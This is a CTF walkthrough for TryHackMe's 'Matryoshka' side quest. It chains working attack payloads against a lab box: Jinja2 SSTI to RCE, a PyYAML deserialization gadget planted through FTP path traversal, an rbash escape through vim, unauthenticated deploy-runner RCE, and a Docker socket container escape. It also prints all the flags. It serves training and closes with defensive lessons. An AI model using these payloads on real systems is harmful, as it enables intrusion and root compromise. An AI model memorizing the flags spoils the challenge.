---
id: "THM-AOC26-SQ06"
title: "TryHackMe Advent of Cyber 2026 SQ6: The Matryoshka"
excerpt: "A trust-boundary review of nested services, from deceptive discovery results through unsafe input processing and exposed container management."
date: "2027-01-01"
updated: "2027-01-01"
tags: ["WRITEUP", "TRYHACKME", "ADVENT-OF-CYBER-2026", "SIDE-QUEST", "LINUX", "HARD", "CONTAINERS"]
category: "WRITEUP"
platform: "TRYHACKME"
target_os: "LINUX"
difficulty: "HARD"
icon: "ShieldAlert"
author: "0x7CC"
published: true
---

**Side Quest 6: The Matryoshka** is a **Hard** boot2root challenge worth **90 points**, built around the idea of a Russian nesting doll: every service you break into hands you the key to the next, with each layer assuming the previous one held.

The box opens with **~275 decoy ports** (portspoof), so the real challenge begins with separating the handful of genuine services from the noise. The main chain runs through **five nested containers** — Operator Portal → Builder → SSH Gate → Deploy Runner → Host — plus one **standalone Redis** service that sits off to the side.

### Flag Summary

| # | Objective | Flag |
|---|---|---|
| 1 | Through the first wall (Portal SSTI) | `THM{the_portal_was_only_the_first_wall}` |
| 2 | Feed the stream (FTP → Builder) | `THM{the_stream_compiles_what_you_feed_it}` |
| 3 | A shell that isn't a shell (rbash escape) | `THM{a_shell_that_isnt_a_shell}` |
| 4 | Out of the box (Deploy Runner RCE) | `THM{the_socket_was_the_skeleton_key}` |
| 5 | Past the last wall (Docker socket escape) | `THM{root_in_a_box_is_not_root_on_the_mountain}` |
| 6 | The one service standing all alone (Redis) | `THM{nothing_in_this_town_is_where_it_should_be}` |

All six flags are confirmed in the collected writeup repository.

---

### Phase 1: Reconnaissance — Cutting Through the Noise

A full TCP scan returns hundreds of open ports in suspicious contiguous bands (1500–1549, 2300–2349, 4100–4149, etc.). This is **portspoof**: every port in a range answers with a canned, service-looking banner to defeat `nmap -sV`.

Banner-grabbing is useless, and nothing sits on the port you expect. The technique that cuts through the fog is **body-hash deduplication**:

```bash
# For every open port, fetch the HTTP root, hash the body, and group by hash
cat /tmp/ports.txt | xargs -P20 -I{} sh -c '
  b=$(curl -s -m4 "http://$TARGET:{}/");
  [ -z "$b" ] && exit;
  h=$(printf "%s" "$b" | md5sum | cut -c1-8);
  t=$(printf "%s" "$b" | grep -oiE "<title>[^<]*");
  echo "{} $h $t"
' | sort -k2,2
```

Decoy pages are byte-identical and collapse into a single hash. A **unique hash is a real application**. After the fold, the genuine stack emerges: an **Operator Portal** (real SSTI), an **FTP ingest pipeline**, a **password-auth SSH gate**, a **mail stack**, a **git-UI mock**, and **Redis** — the one genuinely lonely service.

> **Decoys to ignore**: The Apache/2.4.49 banner is bait (CVE-2021-41773 is patched). Several "calculator" apps render `{{7*7}}` as `49` but reflect `{{7*'7'}}` literally — they are sandboxed arithmetic evaluators, not Jinja2. Only the Operator Portal is real SSTI. Fake git/chat mocks contain "rotated" credentials that are deliberately non-functional.

---

### Phase 2: Flag 1 — Operator Portal SSTI → RCE

The real web app is the Operator Portal, a Flask service hiding behind the spoofed Apache banner. It has a node-lookup form at `/status?node=`.

**Confirm SSTI:**

```bash
curl -s -G --data-urlencode 'node={{7*7}}' "http://$TARGET:5723/status"
# Response contains 49
```

To distinguish real Jinja2 from the sandboxed decoys, test `{{7*'7'}}` — real Jinja2 renders `7777777`.

The app concatenates user input directly into a template:

```python
node = request.args.get("node", "")
tmpl = "...<b>" + node + "</b>..."
return render_template_string(tmpl)
```

**From SSTI to RCE:**

```bash
curl -s -G --data-urlencode \
  "node={{cycler.__init__.__globals__.os.popen('id;cat /app/flag.txt').read()}}" \
  "http://$TARGET:5723/status"
```

This returns `uid=0(root)` — root inside the portal container — and the flag:

```text
THM{the_portal_was_only_the_first_wall}
```

The container also holds `/etc/relay/pipeline.conf`, which maps the ingest chain: **drop (anonymous FTP) → collector → builder**. That is the road to flag 2.

---

### Phase 3: Flag 2 — FTP → Unsafe YAML Deserialization

The pipeline config points at an anonymous FTP dropbox on port **7319**. It accepts telemetry lines shaped:

```text
timestamp|source|message
```

A background **collector** files each record under a path built from the `source` field (a path-traversal primitive). A **builder** then compiles any `.yml` it finds in `/ingest/normalized/manifests/` using an **unsafe `yaml.load`**.

Two bugs chain: path traversal in `source` and PyYAML deserialization in the builder.

**Plant the gadget:**

```bash
printf '%s\n' \
'2026-01-01T00:00:00Z|../manifests/pwn.yml|!!python/object/apply:os.system ["<cmd>"]' \
> /tmp/pwn.log

curl -s -u anonymous:anonymous -T /tmp/pwn.log "ftp://$TARGET:7319/pwn.log"
```

**Exfiltrating the flag:** The builder is a separate container, so you need a channel back. It writes its `.build` receipts into `/ingest/normalized/status`, which maps to the FTP-readable `processed/` directory. Use the gadget to copy the flag there:

```bash
<cmd> = D=$(dirname $(find /ingest -name pwn.yml.build -print -quit 2>/dev/null)); \
        cp /opt/build/flag.txt $D/F2FLAG
```

Then read it back over FTP:

```bash
curl -s "ftp://$TARGET:7319/processed/F2FLAG"
```

This yields:

```text
THM{the_stream_compiles_what_you_feed_it}
```

**Bonus**: The builder's environment leaks the next credential — `RELAY_DEPLOY_USER=relay`, `RELAY_DEPLOY_PASS=...`, `RELAY_DEPLOY_HOST=gate`.

> **Gotcha**: Never put a `|` in your command — it is the telemetry delimiter and will truncate the payload. Use `find ... -print -quit` instead of piping to `head`.

---

### Phase 4: Flag 3 — rbash Escape and SUID Helper

The leaked credentials log into the **SSH gateway on port 4117**:

```bash
ssh -p 4117 relay@$TARGET
```

This drops you into **rbash** — a restricted shell with no `cd`, no `/` in command names, and a single PATH directory of symlinks (`cat`, `echo`, `id`, `ls`, `pwd`, `vi`, `whoami`). But `vi` is real **vim**, a classic rbash escape vector.

**Interactive escape:**

```bash
vi
:set shell=/bin/bash
:shell
```

**Non-interactive (cleaner for automation):**

```bash
sshpass -p '<pass>' ssh -tt -p 4117 relay@$TARGET \
  'vi -c ":set shell=/bin/bash" -c ":!/usr/local/bin/relay-token >/tmp/rt 2>&1" -c ":q!"'
```

`relay-token` is a **SUID-root helper** that prints the flag when executed past the restricted shell. Read it back:

```bash
sshpass -p '<pass>' ssh -p 4117 relay@$TARGET 'cat /tmp/rt'
```

This yields:

```text
THM{a_shell_that_isnt_a_shell}
```

> **Gotcha**: Single-quote the whole remote command so your local shell doesn't eat the `!` as history expansion.

---

### Phase 5: Flag 4 — Deploy Runner RCE and Host Filesystem Mount

The gate is **dual-homed**:

```bash
hostname -i
# 172.18.0.4 172.20.0.2
```

So it straddles two networks: the original pipeline network and a second internal network (`172.20.0.0/16`). On the deploy network sits an **unauthenticated deploy runner** on port `8000`, whose `POST /deploy` runs an arbitrary shell command as **root** with the host filesystem mounted at `/host`.

The gate is minimal (only busybox: `nc`, `wget`), so scan from it using bash's built-in `/dev/tcp`:

```bash
for i in $(seq 1 40); do
  timeout 1 bash -c "exec 3<>/dev/tcp/172.20.0.$i/8000" 2>/dev/null && echo "172.20.0.$i OPEN"
done
```

The runner answers (e.g., `172.20.0.3:8000`). Its help page confirms the API:

```text
POST /deploy
body = the deploy step (shell) to run in the sandbox
```

Send it the host root flag:

```bash
CMD='cat /host/root/host_root.flag; id'
printf 'POST /deploy HTTP/1.0\r\nHost: x\r\nContent-Length: %d\r\n\r\n%s' \
  "${#CMD}" "$CMD" | busybox nc 172.20.0.3 8000
```

This returns `uid=0(root)` and:

```text
THM{the_socket_was_the_skeleton_key}
```

> **Gotcha**: Driving this through rbash and busybox is fiddly. Build each script locally, base64 it, then decode-and-run it on the gate via the vim `:!` escape — this sidesteps nested quoting across AttackBox → SSH → rbash → vim → bash.

---

### Phase 6: Flag 5 — Docker Socket Escape

The vault flag sits at `/opt/relay/vault/flag.txt`, but reading it from the deploy sandbox is **AppArmor-blocked even as root**:

```bash
cat /host/opt/relay/vault/flag.txt
# Permission denied
```

The sandbox does, however, expose the skeleton key its flag name promised: a **Docker socket at `/host/run/docker.sock`**, plus the host's Docker binary at `/host/usr/bin/docker`. The binary won't run inside the minimal container (missing host libs), so **chroot into `/host`** to run it with the host's own libraries:

```bash
chroot /host /usr/bin/docker -H unix:///run/docker.sock images
```

With control of the host's Docker daemon, escape by launching a **fresh container** — one that gets Docker's default profile instead of the deploy sandbox's restrictive one — with the host root bind-mounted:

```bash
chroot /host /usr/bin/docker -H unix:///run/docker.sock run --rm \
  --security-opt apparmor=unconfined \
  -v /:/rootfs alpine:3.20 \
  cat /rootfs/opt/relay/vault/flag.txt
```

This yields:

```text
THM{root_in_a_box_is_not_root_on_the_mountain}
```

The lesson: container root is not host root — until the container can spawn another container with a weaker security profile.

---

### Phase 7: Flag 6 — Standalone Redis (Off the Main Chain)

Flag 6 is independent of the nested chain — it is the room's "warm room," findable on its own. Among all the decoy ports, exactly **one real Redis** answers on external port **2341**, unauthenticated:

```bash
printf 'KEYS *\r\n' | nc $TARGET 2341
printf 'GET cypher:side_flag\r\n' | nc $TARGET 2341
```

The keyspace holds `cypher:note` (a hint about the port shenanigans) and `cypher:side_flag`, which contains:

```text
THM{nothing_in_this_town_is_where_it_should_be}
```

Redis is **hardened against RCE** here (`CONFIG` and `MODULE` locked, Lua sandboxed), so there is no need to waste time escalating it — just read the key. The lesson: not every finding has to be part of one long chain.

---

### Complete Attack Chain Summary

| Phase | Layer | Vulnerability | Key Technique |
|---|---|---|---|
| 1 | Recon | Portspoof noise | Body-hash dedup to isolate real services |
| 2 | Operator Portal | Jinja2 SSTI | `{{cycler.__init__.__globals__.os.popen(...)}}` |
| 3 | FTP → Collector → Builder | Path traversal + unsafe `yaml.load` | Telemetry `source` traversal to plant YAML gadget |
| 4 | SSH Gate | rbash + SUID helper | `vi` shell escape + `relay-token` |
| 5 | Deploy Runner | Unauthenticated RCE, host FS mounted | `POST /deploy` with raw shell command as root |
| 6 | Host | Docker socket exposure | `chroot /host docker run --security-opt apparmor=unconfined` |
| 7 | Redis | Unauthenticated Redis | Direct `GET` of the flag key |

### Defensive Takeaways

Each wall in The Matryoshka is a textbook misconfiguration, and each layer assumed the one before it held:

- **SSTI**: Never concatenate user input into a rendered template. Pass it as a bound variable and keep autoescape on. A sandboxed environment is a backstop, not the fix.
- **Unsafe deserialization**: Use `yaml.safe_load` (or an explicit safe loader) on anything untrusted.
- **Path traversal**: Treat all ingested fields as hostile; canonicalize and confine writes to an allow-listed directory.
- **Restricted shells**: `rbash` is not a security boundary when an allowed tool (like `vi`) can spawn a shell. Use a real allow-list via `ForceCommand` and drop interactive editors.
- **Unauthenticated internal RCE**: Internal services still need authentication, authorization, and least privilege. A deploy runner should never execute arbitrary shell as root, and never with the host filesystem mounted.
- **Docker socket exposure**: A reachable `docker.sock` is root on the host. Never mount it into a workload.
- **Unauthenticated Redis**: Bind to localhost, require authentication, and isolate the network.